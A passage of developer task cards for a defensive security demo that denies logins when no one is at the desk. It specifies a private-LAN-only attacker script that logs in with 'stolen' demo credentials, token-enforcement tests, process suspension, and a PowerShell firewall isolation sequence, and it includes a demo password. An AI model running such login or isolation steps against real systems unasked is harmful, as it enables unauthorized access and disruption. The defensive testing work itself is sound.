3. If `st.body_in(zone)`: `ctx.emit("auth.verified", severity="info", layer="digital", title="Login verified by physical presence", zone=zone, host=host, data={"user":user,"host":host,"zone":zone})`; return `None`. (R6.)
4. Else deny: `d = Decision("deny", f"No one is physically at {host}")`. If `ctx.cooldown(f"login_no_body:{user}", cooldown_s)`:
   - `ctx.alert("alert.login_no_body", severity="high", title=f"Login for {user} denied: nobody at {host}", explanation=<below>, response=<below>, csf=["PR.AA-03","DE.CM-03","DE.AE-03"], zone=zone, host=host, data={"user":user,"source_ip":ip,"kind":kind}, related=[<id of the latest ctx.recent("auth.attempt", 15, data__user=user, data__source_ip=ip) event, if any>])`
   - explanation (lock on): `"<Name>'s password was used from <ip> while nobody was at the desk. Treating it as stolen credentials: login denied, <host> locked."`; (lock off): `"... Treating it as stolen credentials: login denied."`
   - response: `"login denied, <host> locked"` / `"login denied"`.
   - if `lock_on_deny`: `ctx.command(host, "lock", reason="login without a body")`.
   Return `d` in every deny case (also when the cooldown suppressed the alert).
`<Name>` = `bindings.display_name(user)`. Contract §24.2 tags for this alert are exactly the three ids above (`RS.MI-01` belongs to the `response.*` events that B creates).

`on_event(auth.unlock)`: `host = ev["host"]`, `zone = bindings.zone_for_host(host)`; if `zone is None` return. If `presence_available(st)` and `not st.body_in(zone)`: remember `self._pending[host] = (ev["id"], ev["ts"])` (keep the first). Else nothing.
`on_tick(now, st, ctx)`: for each pending host: if `st.body_in(zone)` now -> drop it; elif `now - ts > unlock_grace_s` -> drop it and, if `ctx.cooldown(f"unlock_no_body:{host}", cooldown_s)`: `ctx.alert("alert.unlock_no_body", severity="high", title=f"{host} unlocked with nobody at the desk", explanation=f"{host} was unlocked while nobody was at the desk (remote desktop or automation?). The session was locked again.", response=f"{host} locked" or "alert only" when lock_on_deny is false, csf=["PR.AA-03","DE.CM-03","DE.AE-03"], zone=zone, host=host, related=[ev_id])` + `ctx.command(host, "lock", reason="unlock without a body")` when `lock_on_deny`. (Unlock while sensing unavailable: no alert; documented gap.)

### Steps
1. Implement the rule file.
2. Append the tests (section banner `# --- LoginVsBodyRule ---`) to `backend/tests/test_rules_c.py`, using `fakes_c.FakeState/FakeCtx` and `Bindings(hosts_path=tmp, users_path=tmp)` (tmp yaml: ana -> DESK-01/desk; bogdan unbound). Cases: (1) desk empty -> `Decision.decision == "deny"`, reason `"No one is physically at DESK-01"`, exactly one alert `alert.login_no_body` severity `high`, `data.csf == ["PR.AA-03","DE.CM-03","DE.AE-03"]`, `data.response == "login denied, DESK-01 locked"`, `ctx.commands == [("DESK-01","lock",None)]`; explanation equals `"Ana's password was used from 192.168.43.23 while nobody was at the desk. Treating it as stolen credentials: login denied, DESK-01 locked."`; (2) body in desk -> returns `None`, one `emitted` event type `auth.verified` with `data == {"user":"ana","host":"DESK-01","zone":"desk"}`, no alerts, no commands; (3) `lock_on_deny` false -> deny + alert, no commands, explanation does not contain "locked"; (4) sensing `blinded` and `uncalibrated` with an empty desk -> `None`, one alert severity `medium` with `data.degraded is True`, no commands, no deny; (5) second auth check 5 s later -> still deny, still 1 alert, still 1 command; at +31 s -> 2 alerts; (6) unbound user `bogdan` -> `None`, no events; (7) `host_hint="DESK-01"` for an unknown user `zed` with hosts.yaml binding the host -> deny; (8) unlock with empty desk: tick at 1.0 -> no alert, tick at 2.5 -> one `alert.unlock_no_body` + lock command, tick at 3.0 -> no second alert; (9) unlock with empty desk but `st.occupied.add("desk")` at 1.0 -> no alert at 2.5; (10) unlock with a body present -> nothing; (11) unlock on a host without a zone binding -> nothing; (12) every alert passes `FakeCtx`'s title length and severity asserts.
3. Register the rule and add the config block.

### Acceptance criteria (all must pass)
- [ ] `pytest backend/tests/test_rules_c.py -q -k LoginVsBody or login` → all cases above pass (name the test functions `test_login_*`).
- [ ] `python -c "import sys; sys.path.insert(0,'backend'); from bvl.rules.login_vs_body import LoginVsBodyRule"` exits 0.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
`FakeState(occupied={"desk"})` toggles the body; `FakeCtx.auth_check(rule, st, req, at=...)`. Integration is in C2.4.

### HUMAN steps (if any)
none

### Out of scope
Exfil (C3.2), brute force (C3.3), portal (C2.2). The `auth.login`/`response.deny_login` events (B1.5 creates them from the Decision).

### Gotchas
- Never sleep/block in the rule (contract §13.4); the unlock grace uses `on_tick` + timestamps.
- Use `ev["ts"]`/`now`, never `time.time()`.
- `ctx.alert` rejects unknown CSF ids: the three ids must exist in D's `csf.py` (D6.1/D6.2). Until then `FakeCtx` skips the check when `bvl.csf` is not importable.
- Return the same `Decision` object type the engine expects (`c_common.Decision`).

### If blocked
If B's engine/`Decision` differs from the assumption in C3.4, adapt `c_common.py` only and tell B. If `config/rules.yaml` does not exist yet, rely on code defaults and skip the config edit (note it in the PR).

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "LoginVsBodyRule + tests", "check the allow/deny/degraded branches and auth.verified (R6)".

---

## C4.1 · Attack scripts: `_safety.py`
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** S · **Milestone:** C2 · **Hardware:** no
**Depends on:** B0.1 · **Blocks:** C4.2, C4.3, C4.4, C4.5
**Covers (old IDs):** C4.1 (new ID: the `_safety.py` row of role C C-4)
**Read first:** contract §18.9-10; role C C-4

### Goal
One shared guard that every attack script calls first: refuse any target that is not a private-network address, and print what is about to happen.

### Files
- Create: `tools/attack/_safety.py`, `tools/tests/test_safety.py`
- Modify: none
- Do NOT touch: other `tools/` files

### Interface (exact)
```python
# tools/attack/_safety.py
class RefusedTarget(SystemExit): ...                     # exit code 2
def resolve_private(target: str) -> str
    # target = hostname or IP literal. Resolve with socket.getaddrinfo(target, None) (all results). EVERY resolved address must satisfy ipaddress.ip_address(addr).is_private.
    # returns the first resolved address as a string. Otherwise prints to stderr and raises RefusedTarget(2):
    #   REFUSED: <target> resolves to <ip>, which is not a private address. Attack scripts only run on the demo LAN.
    # unresolvable name: REFUSED: cannot resolve <target>.
def check_url(url: str) -> str
    # urllib.parse.urlsplit(url).hostname -> resolve_private(); no host -> RefusedTarget("REFUSED: no host in URL <url>"); returns the resolved IP
def announce(action: str, ip: str) -> None
    # prints: [attack-sim] about to: <action> -> <ip> (private LAN only)
```
No bypass flag or environment variable may exist.

### Steps
1. Implement the three functions with `ipaddress` and `socket` only (no third-party deps).
2. Tests (`tools/tests/test_safety.py`, monkeypatch `socket.getaddrinfo` where DNS is needed): `10.1.2.3`, `172.16.0.5`, `172.31.255.1`, `192.168.43.10` accepted; `8.8.8.8`, `1.1.1.1`, `172.32.0.1` refused with exit code 2 and the exact REFUSED line on stderr (capsys); `127.0.0.1` accepted (`is_private` is True for loopback: allows local testing); hostname resolving to a private IP accepted; hostname resolving to `["192.168.0.5", "8.8.8.8"]` (mixed) refused; unresolvable -> refused with "cannot resolve"; `check_url("http://192.168.43.23:9000/upload")` returns `"192.168.43.23"`; `check_url("http://8.8.8.8/x")` refused; `check_url("nohost")` refused; `announce("POST /login", "192.168.43.10")` prints exactly `[attack-sim] about to: POST /login -> 192.168.43.10 (private LAN only)`.

### Acceptance criteria (all must pass)
- [ ] `pytest tools/tests/test_safety.py -q` → all pass.
- [ ] `py -c "import sys; sys.path.insert(0,'tools/attack'); import _safety"` exits 0.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
Monkeypatched DNS.

### HUMAN steps (if any)
none

### Out of scope
The scripts themselves. Rate limiting.

### Gotchas
- `is_private` is the check the role file specifies; it also accepts loopback and link-local. That is fine (guardrail §18.9 is about public targets).
- Check ALL resolved addresses, not just the first (DNS rebinding with a mixed answer).

### If blocked
none.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "_safety guard", "check the mixed-DNS refusal".

---

## C4.2 · `remote_login.py`
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** S · **Milestone:** C2 · **Hardware:** no
**Depends on:** C4.1, C2.2 (response codes/headers) · **Blocks:** C2.4
**Covers (old IDs):** C4.2 (new ID: `remote_login.py` row of role C C-4)
**Read first:** role C C-4; C2.2 card (the `X-CorpAI-Decision` header)

### Goal
Plays the attacker in scenario 3: logs into the CorpAI portal from the ATTACKER laptop with "stolen" credentials and prints the portal's decision.

### Files
- Create: `tools/attack/remote_login.py`, `tools/tests/test_remote_login.py`
- Modify: none
- Do NOT touch: `portal/`

### Interface (exact)
CLI: `py tools\attack\remote_login.py --portal http://<soc>:8100 --user ana --password <pw>` (all three required; no defaults).
Behaviour: `ip = _safety.check_url(portal)`; `_safety.announce(f"POST {portal}/login as user '{user}'", ip)`; `httpx.post(f"{portal}/login", data={"username": user, "password": password}, follow_redirects=False, timeout=10)`. Map `X-CorpAI-Decision` (fallback: status code):
| Response | Console line after `Portal replied HTTP <code>` | Exit code |
|---|---|---|
| 303 / header `allow` | `DECISION: ALLOWED (session cookie issued)` | 0 |
| 403 / `deny` | `DECISION: DENIED - Access blocked: physical presence at your workstation could not be verified. Security has been notified.` | 3 |
| 401 / `bad_password` | `DECISION: WRONG PASSWORD` | 4 |
| 429 / `locked_out` | `DECISION: RATE-LIMITED (this IP is locked out)` | 5 |
| other | `DECISION: UNKNOWN (HTTP <code>)` | 1 |
Connection error: `ERROR: cannot reach <portal>: <message>`, exit 1. Refused target: exit 2 (from `_safety`). The password is never printed.
Expected console output for scenario 3 (room empty):
```
[attack-sim] about to: POST http://192.168.43.10:8100/login as user 'ana' -> 192.168.43.10 (private LAN only)
Portal replied HTTP 403
DECISION: DENIED - Access blocked: physical presence at your workstation could not be verified. Security has been notified.
```
Structure: `def main(argv=None) -> int` plus `if __name__ == "__main__": sys.exit(main())`.

### Steps
1. Implement the script (`argparse`, `httpx`).
2. Test with a local `http.server.ThreadingHTTPServer` on `127.0.0.1:<free port>` in a thread, handler returning the table's status + header per a mutable mode: 303 allow, 403 deny, 401, 429, 500; assert exit codes and the exact DECISION lines (capsys); `--portal http://8.8.8.8:8100` -> exit 2 and no HTTP request made; unreachable port -> exit 1; the password string never appears in captured output.

### Acceptance criteria (all must pass)
- [ ] `pytest tools/tests/test_remote_login.py -q` → all pass.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
Local stub server (above). Manual: portal + fake backend (C2.2 step 5): `py tools\attack\remote_login.py --portal http://127.0.0.1:8100 --user ana --password CorpAI-Demo-Ana-1`.

### HUMAN steps (if any)
none (run on the ATTACKER laptop in C2.4).

### Out of scope
Brute force (C4.5). Using the session cookie after allow.

### Gotchas
- `follow_redirects=False`: the 303 is the signal.
- Attacker laptop needs `httpx` installed (same venv as the backend).

### If blocked
none.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "remote_login.py", "check exit codes table".

---

## C6.1 · Review B's token checks + security tests
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** S · **Milestone:** C2 · **Hardware:** no
**Depends on:** B1.6 (agent hub), B1.7 (API) · **Blocks:** none
**Covers (old IDs):** C6.1
**Read first:** contract §12.1, §12.2, §17; role B B1.6/B1.7

### Goal
Check that B really enforces `BVL_TOKEN` everywhere (contract §17) and lock it in with tests, so a refactor cannot silently open the API.

### Files
- Create: `backend/tests/test_security_c.py`
- Modify: none (report problems to B as GitHub issues/PR comments; do not edit B's files)
- Do NOT touch: `backend/app.py`, `backend/bvl/core/*`

### Interface (exact)
Tests (use `fastapi.testclient.TestClient` on B's `app` with env `BVL_TOKEN=test-token-123`; adapt the import to how B builds the app, e.g. `sys.path.insert(0,'backend'); from app import app`). Write-endpoint list from contract §12.1: `POST /api/events`, `POST /api/ingest/lines`, `POST /api/auth/check`, `POST /api/control/arm`, `/disarm`, `/calibrate_empty`, `/calibrate_zone`, `/reset_count`, `/release`, `/lock`, `/mode`, `/channel`.
1. `test_write_endpoints_reject_missing_token`: each endpoint, no `Authorization` header -> HTTP 401.
2. `test_write_endpoints_reject_wrong_token`: header `Authorization: Bearer wrong` -> 401. Also `Authorization: Bearer ` (empty) and `Basic abc` -> 401.
3. `test_correct_token_not_401`: with the right token the status is not 401/403 (400/422 for an empty body is fine).
4. `test_auth_failure_event`: after a bad-token request the event list (`GET /api/events?since=0`) contains a `system.auth_failure` with severity `medium`.
5. `test_ws_agent_bad_token_closes_4401`: `client.websocket_connect("/ws/agent")`, send hello with a wrong token, expect the close code 4401 (`WebSocketDisconnect.code == 4401`).
6. `test_ws_agent_good_token_welcome`: right token -> `{"kind":"welcome"}`.
7. `test_token_compare_is_constant_time`: static check: `Path("backend").rglob("*.py")` text contains `compare_digest` and no line compares the token with `==` (regex `token\s*==|==\s*\w*token` over lines that mention BVL_TOKEN) — report matches in the failure message.
8. `test_dashboard_token_injection_documented`: `GET /` returns 200 (the demo-grade token injection is a known limit, C6.3); assert only that it does not return the token on any `/api/*` GET without auth: `GET /api/state` response text does not contain the token string.
Any test whose target does not exist yet is marked `pytest.skip("not implemented yet: <endpoint>")`, never deleted.

### Steps
1. Read B's `backend/bvl/core/agents.py` and `api.py`; list findings (missing checks, `==` token comparison, unauthenticated write endpoints, token logged) as a short PR description section "Findings".
2. Write the tests; run them; for each failure open a GitHub issue for B (`gh issue create`) with the failing test name. Do not fix B's code.

### Acceptance criteria (all must pass)
- [ ] `pytest backend/tests/test_security_c.py -q` → all pass or skip (a skip needs a reason string naming the missing endpoint); zero failures once B's issues are fixed.
- [ ] PR description lists findings (or "none").
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
TestClient.

### HUMAN steps (if any)
none

### Out of scope
TLS, replay protection, rate limiting of the API (C6.3/C6.4 list them as known limits).

### Gotchas
- `POST /api/auth/check` is also a write endpoint: the portal sends the bearer token.
- Do not print the token in assertion messages.

### If blocked
If B's app is not importable yet, write the tests with `pytest.importorskip("app")` at the top and merge; they start running when B lands.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "token tests + findings", "list any issue opened for B".

---

## C2.4 · Scenario 3 in sim mode: end-to-end runbook
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** M · **Milestone:** C2 · **Hardware:** partly (DESK-01 lock needs the Windows agent)
**Depends on:** C2.3, C3.1, C4.2, C1.2, B1.9 (`tools/inject.py` + sim), B1.10 (body_check), B1.5/B1.6/B1.7 · **Blocks:** none
**Covers (old IDs):** C2.4 (new ID: role C checkpoint C2 "scenario 3 works in sim mode"; also scenario 1's "login verified")
**Read first:** contract §2 (scenarios 1, 3), §20 (steps 1, 3); B1.9

### Goal
Prove C2: with sim mode on, the attacker's login is denied when the desk is empty and allowed when a body is injected, with all expected events on the timeline. Capture the result as a short script/log for the team.

### Files
- Create: `tools/tests/scenario3_runbook.md` is NOT created; instead add a section "Scenario 3 (login without a body)" to `agent/README.md`? No: put the result in the PR description only.
- Modify: none
- Do NOT touch: B's backend code (report problems to B)

### Interface (exact)
No new code. Commands (SOC laptop = backend + portal; set `$env:BVL_TOKEN` from `.env` in every PowerShell):
1. Backend: `.venv\Scripts\python.exe -m uvicorn app:app --app-dir backend --host 0.0.0.0 --port 8000`
2. Portal: `.venv\Scripts\python.exe -m uvicorn portal:app --app-dir portal --host 0.0.0.0 --port 8100`
3. Sim mode: `curl.exe -s -X POST http://127.0.0.1:8000/api/control/mode -H "Authorization: Bearer $env:BVL_TOKEN" -H "Content-Type: application/json" -d "{\"mode\":\"sim\"}"` -> `{...}` ok; `GET /api/state` shows `"mode":"sim"`.
4. (Optional, for the lock) DESK-01: agent running and connected (`GET /api/state` -> `agents.DESK-01.connected: true`).
5. Empty room: no `zone.enter` injected. ATTACKER (or the SOC itself using the SOC's IP): `py tools\attack\remote_login.py --portal http://<soc_ip>:8100 --user ana --password CorpAI-Demo-Ana-1`.
6. Events check: `curl.exe -s "http://127.0.0.1:8000/api/events?since=0&limit=200" -H "Authorization: Bearer $env:BVL_TOKEN"` and look for the types below.
7. Body present: `py tools\inject.py zone.enter --zone desk`, then repeat step 5.

### Steps
1. Run steps 1-6 and record the output. Expected for step 5: console `DECISION: DENIED - Access blocked: physical presence at your workstation could not be verified. Security has been notified.`, exit code 3 (`$LASTEXITCODE`).
2. Expected event types after step 5 (in order, ts ascending): `auth.attempt` (data.password_ok true, `data.body_check.body == false`, `zone == "desk"`), `auth.login` (decision deny), `alert.login_no_body` (severity high, `data.csf == ["PR.AA-03","DE.CM-03","DE.AE-03"]`, explanation starts "Ana's password was used from"), `response.deny_login`, then `response.lock` with `ok true` if the agent is connected (else `response.failed`, which is acceptable for the sim-only check). DESK-01 shows the Windows lock screen (HUMAN observation).
3. Step 7 expected: console `DECISION: ALLOWED (session cookie issued)`, exit code 0; events `auth.attempt` (`body_check.body == true`), `auth.verified` (info, `data == {"user":"ana","host":"DESK-01","zone":"desk"}`), `auth.login` (allow); no new alert.
4. Time it: login -> decision latency from the logs or `Measure-Command { py tools\attack\remote_login.py ... }`; record 5 tries (pitch number "login-gate latency", contract §23).
5. Stop the agent's backend (`Ctrl+C` backend), run step 5 again: expected DENIED (fail closed, portal cannot reach the backend). Restart the backend.

### Acceptance criteria (all must pass)
- [ ] Steps 2, 3 and 5 produce exactly the outputs above (paste the console output + the event type list in the PR description).
- [ ] Latency of 5 tries listed in the PR description.
- [ ] Any mismatch is filed as an issue against the owner (B for events/engine, C for portal/rule).

### How to test without hardware
Everything except the physical lock screen runs on one laptop (sim mode). Without a connected agent expect `response.failed` instead of `response.lock`.

### HUMAN steps (if any)
On DESK-01: observe the lock screen after step 5 and unlock again. On the ATTACKER laptop: run the `remote_login.py` command from another machine at least once (not loopback) and confirm the portal logs show the attacker's IP as `source_ip`.

### Out of scope
Fixing B's bugs. Scenario 6 (C3.5).

### Gotchas
- Windows hotspot is "Public": the inbound rule from contract §6.2 must exist on the SOC laptop or the attacker cannot reach port 8100 (add 8100 to it: `-LocalPort 8000,8100`).
- In sim mode `st.body_in("desk")` is false until you inject `zone.enter --zone desk`.
- After the lock, remember to unlock DESK-01 before the next run.

### If blocked
If B's engine is not ready: run the portal against `agent/tests/fake_backend.py` (`--decision deny` then `a`) to prove the portal half, and run C3.1's pytest for the rule half; report what was skipped.

### Definition of done
No branch/PR (documentation-only verification card): post the result as a comment on the issue and close it with `Closes #<issue#>` in the comment, per docs/WORKFLOW.md. 2 lines: "scenario 3 sim result", "latency numbers".

---

## C1.4 · `suspend` / `resume` commands
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** S · **Milestone:** C3 · **Hardware:** no
**Depends on:** C1.1 · **Blocks:** C1.6, C3.2 (the rule sends `suspend`)
**Covers (old IDs):** C1.4
**Read first:** contract §12.2 (cmd list), §11.2 (`response.suspend`); role C C1.4

### Goal
Stop an exfiltrating process instantly without killing it (so it can be inspected), refusing to touch critical system processes.

### Files
- Create: `agent/procctl.py`, `agent/tests/test_procctl.py`
- Modify: `agent/desk_agent.py` (only `build_agent`: register `suspend`, `resume`)
- Do NOT touch: anything else

### Interface (exact)
```python
# agent/procctl.py
PROTECTED_NAMES = {"csrss.exe", "wininit.exe", "lsass.exe", "services.exe", "winlogon.exe"}   # compared lower-case
def suspend_pid(pid: int, own_pid: int | None = None) -> tuple[bool, str]
def resume_pid(pid: int) -> tuple[bool, str]
SUSPENDED: set[int]        # pids this agent suspended (module-level, for C1.6)
```
Command args: `{"pid": <int>}` for both commands (`args["pid"]` missing or not an int -> `(False, "missing or invalid pid")`).
`suspend_pid` rules (check in this order): `pid < 10` or `pid == (own_pid or os.getpid())` or process name lower-case in `PROTECTED_NAMES` -> `(False, "refused: critical process <name or pid>")`; `psutil.NoSuchProcess` -> `(False, "no such process <pid>")`; `psutil.AccessDenied` -> `(False, "access denied <pid>")`; success -> `p.suspend()`, add to `SUSPENDED`, `(True, "suspended pid <pid> (<name>)")`.
`resume_pid`: `p.resume()`, remove from `SUSPENDED`, `(True, "resumed pid <pid> (<name>)")`; same error mapping.
Handlers: `agent.register_command("suspend", lambda a: procctl.suspend_pid(_pid(a), os.getpid()))` and `"resume"` (a small `_pid(args)` helper that returns the int or None; None -> the "missing or invalid pid" result).

### Steps
1. Implement `procctl.py` and register the handlers.
2. Tests: spawn `subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])`; `suspend_pid(p.pid)` -> ok, `psutil.Process(p.pid).status() == psutil.STATUS_STOPPED` on Linux (on Windows psutil reports `stopped` too; assert via the return value when the status check is flaky), pid in `SUSPENDED`; `resume_pid` -> ok, not in `SUSPENDED`; terminate the child in a `finally`. Refusals: `suspend_pid(1)`, `suspend_pid(0)`, `suspend_pid(os.getpid(), own_pid=os.getpid())`, and a monkeypatched `psutil.Process` whose `.name()` is `"LSASS.EXE"` -> `ok False`, detail starts `refused: critical process`. Nonexistent pid (e.g. 4_000_000) -> `no such process`. Via fake backend: `send_cmd("DESK-01","suspend",{"pid":<child pid>})` -> `cmd_result ok true`; `{"args":{}}` -> `ok false`; `"suspend" in capabilities`.

### Acceptance criteria (all must pass)
- [ ] `pytest agent/tests/test_procctl.py -q` → all pass.
- [ ] `pytest` (whole repo) passes.
- [ ] Windows-only test (`skipif`): suspend/resume a spawned `python -c "import time; time.sleep(30)"` child and see `status() == "stopped"` then `"running"`/`"sleeping"`.

### How to test without hardware
Spawned sleep process (above).

### HUMAN steps (if any)
none (the real upload-stop check is in C1.12).

### Out of scope
Deciding what to suspend (rule C3.2). Resuming on release (C1.6).

### Gotchas
- Suspending (not killing) preserves the process for forensics; a suspended upload holds its socket open: that is why isolation (C1.5) follows.
- psutil on Windows suspends all threads (`NtSuspendProcess`); needs the same or higher privilege: the agent is elevated.
- Windows may let `psutil.Process.name()` raise `AccessDenied` for protected processes: treat it as `access denied`, still safe.

### If blocked
none.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "suspend/resume with protections", "check refusal list".

---

## C1.5 · `isolate` command
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** L · **Milestone:** C3 · **Hardware:** partly (HUMAN on DESK-01)
**Depends on:** C1.1 · **Blocks:** C1.6, C1.7, C3.2
**Covers (old IDs):** C1.5 (role C §C-1.1 "Isolation on Windows", isolate half)
**Read first:** contract §12.2, §17 (always keep the SOC allow rule); role C §C-1.1

### Goal
`isolate` makes DESK-01 reachable only by the SOC, in the safe order (save state, allow SOC first, then block everything else), and reports verification in `cmd_result.detail` within 4 s.

### Files
- Create: `agent/isolation.py`, `agent/tests/test_isolation.py`
- Modify: `agent/desk_agent.py` (only `build_agent`: create `Isolation(cfg)` and register `isolate`)
- Do NOT touch: `agent/release.ps1` (C1.7); release logic is C1.6 (same file `isolation.py`, different function)

### Interface (exact)
```python
# agent/isolation.py
STATE_PATH = Path(__file__).resolve().parent / "state.json"      # git-ignored runtime file (see Gotchas)
PROFILES = ("Domain", "Private", "Public")
def run_ps(script: str, timeout: float = 20.0) -> tuple[int, str, str]
    # subprocess.run(["powershell","-NoProfile","-NonInteractive","-ExecutionPolicy","Bypass","-Command",script], capture_output=True, text=True, timeout=timeout) -> (returncode, stdout, stderr); on non-Windows: (127, "", "powershell not available")
def tcp_reachable(ip: str, port: int, timeout: float = 1.5) -> bool    # socket.create_connection((ip, port), timeout) True/False
class Isolation:
    def __init__(self, soc_ip: str, state_path: Path = STATE_PATH, runner=run_ps, probe=tcp_reachable, clock=time.time) -> None
    def is_isolated(self) -> bool                      # state file has a non-null "isolated_at"
    def isolate(self, args: dict) -> tuple[bool, str]  # this card
```
`state.json` schema (UTF-8 **without BOM**; read with `encoding="utf-8-sig"` to tolerate a BOM; written atomically via temp file + `os.replace`):
```json
{"firewall_profiles": [{"Name": "Domain", "Enabled": "True", "DefaultOutboundAction": "NotConfigured"}, {"Name": "Private", "Enabled": "True", "DefaultOutboundAction": "Allow"}, {"Name": "Public", "Enabled": "True", "DefaultOutboundAction": "Allow"}],
 "isolated_at": 1765011234.5,
 "usbstor_start_prev": 3}
```
(`usbstor_start_prev` belongs to D3.4; preserve unknown keys when rewriting.)
`isolate(args)` steps, in this exact order:
1. If `is_isolated()`: return `(True, "already isolated since <iso time>")` and DO NOT re-save state (re-saving would store the Block policy as "original").
2. **Save state** (PS call 1): `Get-NetFirewallProfile -Profile Domain,Private,Public | Select-Object Name,@{n='Enabled';e={[string]$_.Enabled}},@{n='DefaultOutboundAction';e={[string]$_.DefaultOutboundAction}} | ConvertTo-Json -Compress`. Parse (a single object instead of a list happens with one profile: wrap in a list). Validate: names in `PROFILES`, `Enabled in {"True","False"}`, `DefaultOutboundAction in {"Allow","Block","NotConfigured"}`; invalid or rc != 0 -> `(False, "cannot read firewall state: <stderr first line>")` and change nothing. Write `firewall_profiles` + `isolated_at: clock()` to `state.json` BEFORE any change.
3. **Change** (PS call 2, one script so it is fast):
   ```
   $ErrorActionPreference='Stop'
   Set-NetFirewallProfile -Profile Domain,Private,Public -Enabled True
   Remove-NetFirewallRule -Group 'BVL' -ErrorAction SilentlyContinue
   New-NetFirewallRule -DisplayName 'BVL-allow-soc' -Group 'BVL' -Direction Outbound -RemoteAddress <soc_ip> -Action Allow -Profile Any | Out-Null
   Set-NetFirewallProfile -Profile Domain,Private,Public -DefaultOutboundAction Block
   ```
   The allow rule is created BEFORE the Block (never lose the agent). On rc != 0: attempt the rollback (call the release path, C1.6, if it exists; else restore from the saved state with the same PS statements) and return `(False, "isolate failed: <stderr first line>; rolled back")`.
4. **Verify** with Python sockets (fast; equivalent to `Test-NetConnection`): `soc = probe(soc_ip, 8000)`, `out = probe(args.get("probe_ip","1.1.1.1"), 443)`.
5. If `not soc`: automatic rollback (so we never strand the machine) and `(False, "isolation rolled back: SOC <soc_ip>:8000 unreachable after the change")`.
6. Else return `(True, f"isolated: SOC reachable={soc}, internet reachable={out} (probe {probe_ip}:443)")`. `out == True` is reported but still ok True (an already-open flow cannot be judged by a fresh connect; see Gotchas). `args` optional key `probe_ip` (new name; default `"1.1.1.1"`; the demo may pass the attacker sink IP).
Total budget: PS call 1 ~1 s + call 2 ~1 s + two probes <= 3 s: stay under the backend's 5 s `cmd_result` timeout.

### Steps
1. Write `isolation.py` (`isolate` only; leave a `release` stub raising `NotImplementedError` replaced in C1.6, or implement C1.6's `release` in the same PR if you own both).
2. Register `isolate` in `build_agent`: `iso = Isolation(cfg["soc_ip"]); agent.register_command("isolate", iso.isolate)`; keep `iso` on the agent as `agent.isolation = iso` (C1.6/C1.7 use it).
3. Ask B (in the PR) to add `agent/state.json` to the repo `.gitignore` (B0.1 owns `.gitignore`); until then never `git add` it.
4. Tests with a fake runner that records scripts and returns canned `(rc, stdout, stderr)`: (a) happy path: the recorded scripts are in order [Get-NetFirewallProfile..., change script]; the change script contains `New-NetFirewallRule -DisplayName 'BVL-allow-soc'` BEFORE `-DefaultOutboundAction Block` and contains `-RemoteAddress 192.168.43.10`; `state.json` was written before the second call (assert file content at the moment the fake runner is invoked for call 2); result `(True, ...)` and detail contains `SOC reachable=True`; (b) second `isolate` -> `(True, "already isolated ...")`, runner not called again, state unchanged; (c) invalid state JSON (e.g. `DefaultOutboundAction: "Weird"`) -> `ok False`, no change call; (d) change script rc=1 -> `ok False`, detail contains `rolled back`; (e) `probe` returns False for the SOC -> `ok False` and rollback executed; (f) `Windows`-less default: `run_ps` returns `(127, ...)` on Linux -> `isolate` returns `ok False` "cannot read firewall state"; (g) single-object JSON (one profile) is handled; (h) hostile `soc_ip` (not a plain IPv4 string) -> `ValueError` at `Isolation.__init__` (validate with `ipaddress.ip_address`).
5. Windows-only test (`skipif`): `run_ps("Get-NetFirewallProfile | Select -First 1 Name | ConvertTo-Json -Compress")` returns rc 0 and contains `"Name"`. (Read-only; never run the change script in pytest.)

### Acceptance criteria (all must pass)
- [ ] `pytest agent/tests/test_isolation.py -q` → all pass (tests a-h).
- [ ] `python -c "import sys; sys.path.insert(0,'agent'); import isolation"` exits 0 on Linux.
- [ ] `pytest` (whole repo) passes.
- [ ] HUMAN step in C1.12 later confirms the real behaviour (not required to merge this card).

### How to test without hardware
Fake runner + fake probe (above). Never run the isolation script on a CI/dev Linux box.

### HUMAN steps (if any)
Covered by C1.12 (elevated PowerShell on DESK-01). Quick manual check after merge: `Get-NetFirewallProfile | Select Name,Enabled,DefaultOutboundAction` before and after sending `isolate` (expected after: all three `DefaultOutboundAction` = `Block`; `Get-NetFirewallRule -Group BVL | Select DisplayName,Action` shows `BVL-allow-soc Allow`). Release immediately with `agent\release.ps1` (C1.7) or C1.6.

### Out of scope
`release` (C1.6), failsafe timer and `release.ps1` (C1.7), USB block (D3.4), choosing when to isolate (rule C3.2).

### Gotchas
- **Order matters**: save state -> enable firewall -> allow SOC -> then Block. Reversing it strands the laptop.
- `ConvertTo-Json` turns enums into integers; that is why the script casts with `[string]`.
- Use single quotes inside the PowerShell script (it is passed as one `-Command` argv element).
- Existing established TCP connections may keep flowing after the policy change (Windows Firewall filters new flows): that is exactly why `suspend` (C1.4) is sent first by the rule. C1.12 tests it.
- The agent's WebSocket to the SOC stays up because of the allow rule on `<soc_ip>`.
- Needs an elevated, interactive session; a company-managed laptop may block policy changes: use a personal laptop as DESK-01.
- Honest limit for the pitch (C6.3): production would use switch-port shutdown/quarantine VLAN.

### If blocked
